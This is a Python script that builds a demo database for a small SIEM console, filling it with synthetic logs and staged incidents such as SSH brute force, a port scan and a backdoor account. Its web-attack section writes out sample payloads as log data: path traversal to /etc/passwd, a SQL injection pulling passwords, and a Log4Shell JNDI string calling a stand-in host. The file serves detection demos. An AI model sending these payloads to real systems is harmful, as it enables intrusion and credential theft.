"""Demo dataset for screenshots and trying the console without a live host.

    python -m siem.demo --db database/demo.db      # build (replaces that file)
    SIEM_DEMO=1 SIEM_DB=database/demo.db python app.py

Demo mode is fully separate from real monitoring: it uses its own database,
starts no collectors, and shows a fixed socket snapshot, so nothing about the
machine you run it on (hostname, users, connections) appears on screen.

Every attacker address comes from the documentation ranges reserved by
RFC 5737 (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24); everything else is
private LAN space. Events are fed through the real detection engine, so the
alerts and auto-blocks are genuine rule output.
"""
import argparse
import os
import random
import sys
import time

HOST = "web-01"
LAN_IP = "192.168.1.20"
DEMO_USER, DEMO_PASSWORD = "analyst", "demo-password"

DECOYS = [2121, 2222, 2323, 5901, 8081, 9201]


def _build(now, rnd):
    """Return a time-ordered list of events covering the last 7 days."""
    ev = []

    def add(ts, **kw):
        if ts <= now:
            kw.setdefault("host", HOST)
            ev.append({"ts": ts, **kw})

    day = 86400
    start = now - 7 * day

    # ---- normal background: admin SSH, desktop sessions, sudo, web traffic, LAN syslog
    t = start
    while t < now:
        hour = time.localtime(t).tm_hour
        busy = 8 <= hour <= 19
        # web traffic from LAN and public visitors
        for _ in range(rnd.randint(4, 10) if busy else rnd.randint(0, 3)):
            ip = rnd.choice(["192.168.1.15", "192.168.1.41", "192.168.1.52", "198.51.100.61", "203.0.113.88", "192.0.2.140"])
            path = rnd.choice(["/", "/index.html", "/about", "/blog/hardening-ssh", "/static/app.css", "/static/logo.svg", "/contact"])
            status = rnd.choice([200] * 18 + [304, 404])
            add(t + rnd.uniform(0, 3500), source="files", program="access.log", category="web", action="request",
                outcome="failure" if status >= 400 else "success", severity="low" if status >= 400 else "info",
                src_ip=ip, message=f"GET {path} → {status}",
                raw=f'{ip} - - [-] "GET {path} HTTP/1.1" {status} {rnd.randint(200, 9000)} "-" "Mozilla/5.0"')
        if busy and rnd.random() < 0.35:
            add(t + rnd.uniform(0, 3500), source="journal", program="sshd-session", category="auth", action="login",
                outcome="success", src_ip="192.168.1.15", src_port=rnd.randint(40000, 60000), dst_port=22, user="maria",
                message=f"Accepted publickey for maria from 192.168.1.15 port {rnd.randint(40000, 60000)} ssh2: ED25519 SHA256:q3…")
        if busy and rnd.random() < 0.25:
            cmd = rnd.choice(["/usr/bin/dnf upgrade --refresh", "/usr/bin/systemctl restart nginx", "/usr/bin/journalctl -u nginx",
                              "/usr/bin/certbot renew", "/usr/bin/systemctl status postgresql"])
            add(t + rnd.uniform(0, 3500), source="journal", program="sudo", category="privilege", action="sudo",
                outcome="success", user="maria", message=f"maria ran as root: {cmd}")
        if rnd.random() < 0.5:
            add(t + rnd.uniform(0, 3500), source="syslog", host="edge-router", program="dnsmasq-dhcp", category="log",
                action="message", outcome="info", severity="info",
                message=f"DHCPACK(br0) 192.168.1.{rnd.randint(30, 90)} {rnd.choice(['phone', 'laptop', 'printer', 'tv'])}")
        if rnd.random() < 0.12:
            ip = f"198.51.100.{rnd.randint(150, 250)}"
            port = rnd.choice([23, 445, 3389, 5900, 1433])
            add(t + rnd.uniform(0, 3500), source="syslog", host="edge-router", program="kernel", category="network",
                action="firewall_drop", outcome="failure", severity="low", src_ip=ip, dst_port=port,
                message=f"Firewall dropped TCP {ip} → 192.168.1.1:{port}")
        t += 3600

    # desktop logins each morning
    for d in range(7):
        base = start + d * day
        morning = base - (base % day) + 8 * 3600 + rnd.uniform(0, 3600) + time.timezone
        add(morning, source="journal", program="gdm-password", category="auth", action="gdm-password_session",
            outcome="success", user="maria", message="gdm-password session opened for maria")

    # nightly backups through the ingest API
    for d in range(7):
        base = now - (d + 1) * day
        ts = base - (base % day) + 2 * 3600 + time.timezone + rnd.uniform(0, 600)
        failed = d == 2
        add(ts, source="ingest", host="nas", program="backup", category="log", action="message",
            outcome="failure" if failed else "success", severity="medium" if failed else "info",
            message="backup job failed: destination /mnt/backup is full" if failed else "nightly backup completed (41.2 GB)")
    add(now - 3 * day + 5000, source="syslog", host="nas", program="smartd", category="log", action="message",
        outcome="info", severity="medium", message="Device: /dev/sdb [SAT], 8 Currently unreadable (pending) sectors")

    # ---- incidents ----------------------------------------------------------------

    # 1. SSH brute force, two waves (5 days ago and ~3 hours ago)
    users = ["root", "admin", "ubuntu", "oracle", "test", "postgres", "git", "pi", "user", "deploy"]
    for wave_start, n in ((now - 5 * day + 7200, 26), (now - 3 * 3600, 34)):
        ts = wave_start
        for _ in range(n):
            u = rnd.choice(users)
            port = rnd.randint(30000, 65000)
            invalid = u not in ("root", "deploy")
            add(ts, source="journal", program="sshd-session", category="auth",
                action="login", outcome="failure", severity="low", src_ip="203.0.113.45", src_port=port, dst_port=22,
                user=u, message=f"Failed password for {'invalid user ' if invalid else ''}{u} from 203.0.113.45 port {port} ssh2")
            ts += rnd.uniform(2, 9)

    # 2. Port scan across the decoys, plus firewall drops (yesterday)
    ts = now - 26 * 3600
    for port in DECOYS:
        add(ts, source="sensors", category="network", action="sensor_connection", outcome="info", severity="low",
            src_ip="198.51.100.23", src_port=rnd.randint(40000, 60000), dst_port=port,
            message=f"Connection to decoy port {port} from 198.51.100.23 — sent nothing")
        ts += rnd.uniform(0.2, 1.5)

    # 3. Web exploitation attempts (6 hours ago)
    ts = now - 6 * 3600
    probes = [("/.env", 404, "secrets probing"), ("/.git/config", 404, "secrets probing"),
              ("/wp-login.php", 404, "scanner probe"), ("/index.php?page=../../../../etc/passwd", 400, "path traversal"),
              ("/search?q=1' UNION SELECT username,password FROM users--", 500, "SQL injection"),
              ("/api/v1/user?id=${jndi:ldap://192.0.2.200/a}", 400, "Log4Shell")]
    for path, status, label in probes:
        add(ts, source="files", program="access.log", category="web", action="exploit_pattern",
            outcome="failure", severity="high", src_ip="192.0.2.77", message=f"{label}: GET {path} → {status}",
            raw=f'192.0.2.77 - - [-] "GET {path} HTTP/1.1" {status} 0 "-" "Mozilla/5.0 zgrab/0.x"')
        ts += rnd.uniform(1, 4)
    for _ in range(24):
        p = rnd.choice(["/admin", "/backup.zip", "/phpmyadmin/", "/server-status", "/config.json", "/old/", "/test.php"])
        add(ts, source="files", program="access.log", category="web", action="request", outcome="failure",
            severity="low", src_ip="192.0.2.77", message=f"GET {p} → 404")
        ts += rnd.uniform(0.5, 3)

    # 4. Failures then a successful SSH login as deploy — the critical one (40 min ago)
    ts = now - 40 * 60
    for u in ("deploy", "deploy", "admin", "deploy"):
        port = rnd.randint(30000, 65000)
        add(ts, source="journal", program="sshd-session", category="auth", action="login", outcome="failure",
            severity="low", src_ip="203.0.113.200", src_port=port, dst_port=22, user=u,
            message=f"Failed password for {'invalid user ' if u == 'admin' else ''}{u} from 203.0.113.200 port {port} ssh2")
        ts += rnd.uniform(20, 60)
    add(ts + 30, source="journal", program="sshd-session", category="auth", action="login", outcome="success",
        src_ip="203.0.113.200", src_port=51122, dst_port=22, user="deploy",
        message="Accepted password for deploy from 203.0.113.200 port 51122 ssh2")

    # 5. Account changes right after (35 min ago)
    add(now - 35 * 60, source="journal", program="useradd", category="account", action="user_created",
        outcome="success", severity="medium", user="sysupdate",
        message="new user: name=sysupdate, UID=1002, GID=1002, home=/home/sysupdate, shell=/bin/bash")
    add(now - 34 * 60, source="journal", program="usermod", category="account", action="group_membership",
        outcome="success", severity="high", user="sysupdate", message="sysupdate added to group wheel")

    # 6. New service exposed (2 days ago)
    add(now - 2 * day + 3000, source="netmon", category="network", action="new_listener", outcome="info",
        severity="medium", dst_port=8000, message="New TCP listener on 0.0.0.0:8000 by python3 (pid 48211)")

    # 7. Local sudo typos (4 days ago)
    ts = now - 4 * day + 1000
    for _ in range(3):
        add(ts, source="journal", program="sudo", category="auth", action="sudo_auth", outcome="failure",
            severity="low", user="maria", message="sudo authentication failure for maria")
        ts += rnd.uniform(4, 12)

    # 8. One-off decoy probes
    for i, (ip, port, sent) in enumerate([("198.51.100.140", 2323, "sent: 'root\\r\\n'"),
                                           ("203.0.113.9", 2222, "sent: 'SSH-2.0-Go'")]):
        add(now - (10 + i * 7) * 3600, source="sensors", category="network", action="sensor_connection",
            outcome="info", severity="low", src_ip=ip, src_port=rnd.randint(40000, 60000), dst_port=port,
            message=f"Connection to decoy port {port} from {ip} — {sent}")

    # 9. Someone guessing the console password (yesterday)
    ts = now - 30 * 3600
    for _ in range(6):
        add(ts, source="console", program="mini-siem", category="auth", action="login", outcome="failure",
            severity="low", src_ip="198.51.100.77", user="admin", message="Failed console sign-in for admin")
        ts += rnd.uniform(3, 15)

    add(now - 20 * 60, source="console", program="mini-siem", category="auth", action="login", outcome="success",
        src_ip="192.168.1.15", user=DEMO_USER, message=f"Console sign-in for {DEMO_USER}")

    ev.sort(key=lambda e: e["ts"])
    return ev


def seed(path, seed_value=7):
    if os.path.exists(path):
        for suffix in ("", "-wal", "-shm"):
            try:
                os.remove(path + suffix)
            except FileNotFoundError:
                pass
    os.environ["SIEM_DB"] = path
    from . import db, detection, response
    db.DB_PATH = path
    db.init()
    from werkzeug.security import generate_password_hash
    db.execute("INSERT INTO users(username, password_hash, is_default) VALUES (?,?,0)",
               (DEMO_USER, generate_password_hash(DEMO_PASSWORD)))
    cfg = db.get_config()
    cfg["response"]["block_duration"] = 7 * 86400
    cfg["response"]["allowlist"] = ["127.0.0.0/8", "::1/128", "192.168.1.0/24"]
    cfg["sources"]["files"] = [{"path": "/var/log/nginx/access.log", "format": "web"}]
    db.save_config(cfg)
    db.set_setting("netmon_known", ["tcp/22", "tcp/80", "tcp/443"])

    detection._new_alert_listeners.clear()
    detection.on_new_alert(response.auto_respond)
    now = time.time()
    rnd = random.Random(seed_value)
    events = _build(now, rnd)
    for e in events:
        eid = db.insert_event(e)
        detection.evaluate(db.query_one("SELECT * FROM events WHERE id=?", (eid,)))

    # make timestamps of derived rows match the story instead of "seed time"
    with db.write_lock:
        c = db.connect()
        c.execute("UPDATE alerts SET created=first_seen, updated=last_seen")
        c.execute("UPDATE blocks SET created=(SELECT a.last_seen FROM alerts a WHERE a.id=blocks.alert_id) WHERE alert_id IS NOT NULL")
        c.execute("UPDATE blocks SET expires=created + 7*86400")
        c.execute("DELETE FROM audit")
        c.commit()

    def alert(rule, entity):
        return db.query_one("SELECT * FROM alerts WHERE rule=? AND entity=? ORDER BY id DESC", (rule, entity))

    def triage(rule, entity, status, note, by_offset):
        a = alert(rule, entity)
        if a:
            db.execute("UPDATE alerts SET status=?, note=?, updated=? WHERE id=?",
                       (status, note, a["last_seen"] + by_offset, a["id"]))
            db.execute("INSERT INTO audit(ts, actor, action, target) VALUES (?,?,?,?)",
                       (a["last_seen"] + by_offset, DEMO_USER, f"alert_{status}", str(a["id"])))

    triage("local_auth_failure", "maria", "resolved", "Confirmed with Maria: mistyped her password after a keyboard swap.", 900)
    triage("new_listener", "tcp/8000", "acknowledged", "Dev preview server started by Maria; asked her to bind it to localhost.", 1800)
    triage("port_scan", "198.51.100.23", "resolved", "Internet background scan. Auto-blocked, nothing reached a real service.", 3600)
    triage("decoy_probe", "198.51.100.23", "resolved", "Part of the scan above.", 3600)
    triage("console_bruteforce", "198.51.100.77", "acknowledged", "Console was briefly exposed on 0.0.0.0. Rebound to localhost.", 1200)
    # the first SSH wave was handled days ago
    first_wave = db.query_one("SELECT id, last_seen FROM alerts WHERE rule='auth_bruteforce' AND entity='203.0.113.45' ORDER BY id LIMIT 1")
    if first_wave:
        db.execute("UPDATE alerts SET status='resolved', note=? WHERE id=?",
                   ("Blocked automatically. Password auth is now disabled on sshd.", first_wave["id"]))

    db.execute("INSERT INTO blocks(ip, reason, created, expires, created_by, enforced, method) VALUES (?,?,?,?,?,1,'app')",
               ("192.0.2.200", "Log4Shell callback host seen in web attack", now - 5.8 * 3600, None, DEMO_USER))
    for ts, action, target in [(now - 7 * 86400 + 600, "sign_in", "192.168.1.15"),
                               (now - 6.9 * 86400, "update_settings", "response"),
                               (now - 5.8 * 3600, "block", "192.0.2.200"),
                               (now - 20 * 60, "sign_in", "192.168.1.15")]:
        db.execute("INSERT INTO audit(ts, actor, action, target) VALUES (?,?,?,?)", (ts, DEMO_USER, action, target))
    db.set_setting("detection_cursor", db.scalar("SELECT MAX(id) FROM events"))
    return len(events), db.scalar("SELECT COUNT(*) FROM alerts"), db.scalar("SELECT COUNT(*) FROM blocks")


# ---------- what demo mode shows instead of live collectors ----------

def statuses():
    from . import db
    counts = {r["source"]: (r["n"], r["last"]) for r in
              db.query("SELECT source, COUNT(*) n, MAX(ts) last FROM events GROUP BY source")}

    def s(key, label, detail, src=None, **extra):
        n, last = counts.get(src or key, (0, None))
        return {"key": key, "label": label, "state": "running", "detail": detail, "error": None,
                "events": n, "last_event": last, "started": time.time() - 7 * 86400, **extra}

    total = db.scalar("SELECT COUNT(*) FROM events")
    return [
        s("journal", "System journal", "Following security-relevant programs (resumed). 48,113 journal entries read."),
        s("syslog", "Syslog receiver", "Listening on UDP and TCP 0.0.0.0:5514",
          senders=[{"ip": "192.168.1.1", "messages": counts.get("syslog", (0,))[0]}]),
        s("sensors", "Decoy sensors", f"Listening on 0.0.0.0 ports {', '.join(map(str, DECOYS))}", ports=DECOYS, failed_ports={}),
        s("netmon", "Socket monitor", "Scanning /proc/net every 10 s"),
        s("files", "Log files", "Tailing 1 file(s)",
          files=[{"path": "/var/log/nginx/access.log", "format": "web", "state": "running", "error": None,
                  "lines": counts.get("files", (0,))[0]}]),
        s("ingest", "HTTP ingest API", "Accepting events on POST /api/ingest"),
        {"key": "detection", "label": "Detection engine", "state": "running",
         "detail": f"{total:,} events evaluated", "error": None, "events": None, "last_event": None},
    ]


def network_snapshot():
    def L(ip, port, proc, pid, proto="tcp", v6=False):
        expo = "all" if ip in ("0.0.0.0", "::") else "loopback" if ip.startswith("127.") or ip == "::1" else "interface"
        return {"proto": proto, "ipv6": v6, "local_ip": ip, "local_port": port, "pid": pid, "process": proc, "exposure": expo}

    me = os.getpid()
    listeners = [L("0.0.0.0", 22, "sshd", 1102), L("::", 22, "sshd", 1102, v6=True), L("0.0.0.0", 80, "nginx", 1240),
                 L("0.0.0.0", 443, "nginx", 1240), L("0.0.0.0", 8000, "python3", 48211),
                 L("127.0.0.1", 5432, "postgres", 1310), L("127.0.0.1", 6379, "redis-server", 1288),
                 L("127.0.0.1", 5000, "python", me), L("0.0.0.0", 5514, "python", me),
                 L("0.0.0.0", 5514, "python", me, proto="udp"), L("0.0.0.0", 5353, "avahi-daemon", 902, proto="udp")]
    listeners += [L("0.0.0.0", p, "python", me) for p in DECOYS]

    def C(rip, rport, lport, proc, pid, state="ESTABLISHED"):
        return {"proto": "tcp", "ipv6": False, "local_ip": LAN_IP, "local_port": lport, "remote_ip": rip,
                "remote_port": rport, "state": state, "pid": pid, "process": proc}

    conns = [C("192.168.1.15", 51544, 22, "sshd", 50311), C("203.0.113.200", 51122, 22, "sshd", 50402),
             C("198.51.100.61", 61022, 443, "nginx", 1241), C("203.0.113.88", 50110, 443, "nginx", 1242),
             C("192.0.2.140", 49822, 443, "nginx", 1241), C("192.168.1.41", 50980, 443, "nginx", 1243),
             C("192.168.1.30", 445, 41220, "mount.cifs", 2210), C("192.0.2.10", 443, 39114, "dnf", 51200, "CLOSE_WAIT")]
    return {"listeners": listeners, "connections": conns, "updated": time.time()}


def main(argv=None):
    p = argparse.ArgumentParser(description="Build the mini-siem demo database.")
    p.add_argument("--db", default=os.path.join("database", "demo.db"))
    p.add_argument("--seed", type=int, default=7)
    a = p.parse_args(argv)
    n, alerts, blocks = seed(a.db, a.seed)
    print(f"Demo database {a.db}: {n} events, {alerts} alerts, {blocks} blocks.")
    print(f"Run:  SIEM_DEMO=1 SIEM_DB={a.db} python app.py   then sign in as {DEMO_USER} / {DEMO_PASSWORD}")


if __name__ == "__main__":
    sys.exit(main())
